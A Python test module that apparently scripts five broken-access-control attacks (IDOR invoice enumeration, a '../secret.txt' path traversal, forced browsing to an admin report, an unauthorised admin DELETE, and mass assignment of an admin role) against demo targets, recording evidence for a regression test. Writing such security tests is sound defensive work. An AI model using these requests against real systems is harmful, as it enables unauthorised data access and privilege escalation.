"""The A01 attacks, written once and run against every target (in-process, uvicorn, Spring Boot).

Author: Animesh Kumar Dubey

Each attack takes an httpx-style client (``fastapi.testclient.TestClient`` or ``httpx.Client``
with a ``base_url``) and returns ``(succeeded, evidence)``. ``evidence`` holds only stable
fields (status codes, owners, roles), so the regression test can store it as a golden file.
"""

from __future__ import annotations

Creds = tuple[str, str]


def idor(client, alice: Creds) -> tuple[bool, dict]:
    """Alice walks the invoice ids and collects everything that is not hers."""
    stolen, statuses = [], {}
    for invoice_id in range(1001, 1006):
        r = client.get(f"/api/invoices/{invoice_id}", auth=alice)
        statuses[str(invoice_id)] = r.status_code
        if r.status_code == 200 and r.json()["owner"] != "alice":
            stolen.append({"id": invoice_id, "owner": r.json()["owner"]})
    return bool(stolen), {"stolen": stolen, "statuses": statuses}


def path_traversal(client, alice: Creds) -> tuple[bool, dict]:
    """``../secret.txt`` from the documents folder; succeeds when the secret comes back."""
    r = client.get("/api/files", params={"name": "../secret.txt"}, auth=alice)
    leaked = r.status_code == 200 and "db_password" in r.json().get("content", "")
    return leaked, {"status": r.status_code}


def forced_browsing(client, alice: Creds) -> tuple[bool, dict]:
    """The admin report with no credentials, then as a plain user."""
    anonymous = client.get("/admin/report")
    as_user = client.get("/admin/report", auth=alice)
    return 200 in (anonymous.status_code, as_user.status_code), {
        "anonymous": anonymous.status_code, "as_user": as_user.status_code}


def missing_function_check(client, alice: Creds) -> tuple[bool, dict]:
    """A plain user calls the admin-only DELETE."""
    r = client.delete("/api/users/carol", auth=alice)
    return r.status_code == 200, {"status": r.status_code}


def mass_assignment(client, alice: Creds) -> tuple[bool, dict]:
    """Alice adds ``role`` to her profile update, then asks who she is."""
    r = client.patch("/api/me", json={"role": "admin"}, auth=alice)
    role = client.get("/api/me", auth=alice).json()["role"]
    return role == "admin", {"status": r.status_code, "role_after": role}


ALL = {"idor": idor, "path_traversal": path_traversal, "forced_browsing": forced_browsing,
       "missing_function_check": missing_function_check, "mass_assignment": mass_assignment}


def run_all(make_client, alice: Creds) -> dict:
    """Run every attack on a fresh client (``make_client()``) so one attack cannot help another."""
    results = {}
    for name, attack in ALL.items():
        with make_client() as client:
            ok, evidence = attack(client, alice)
        results[name] = {"succeeded": ok, **evidence}
    return results
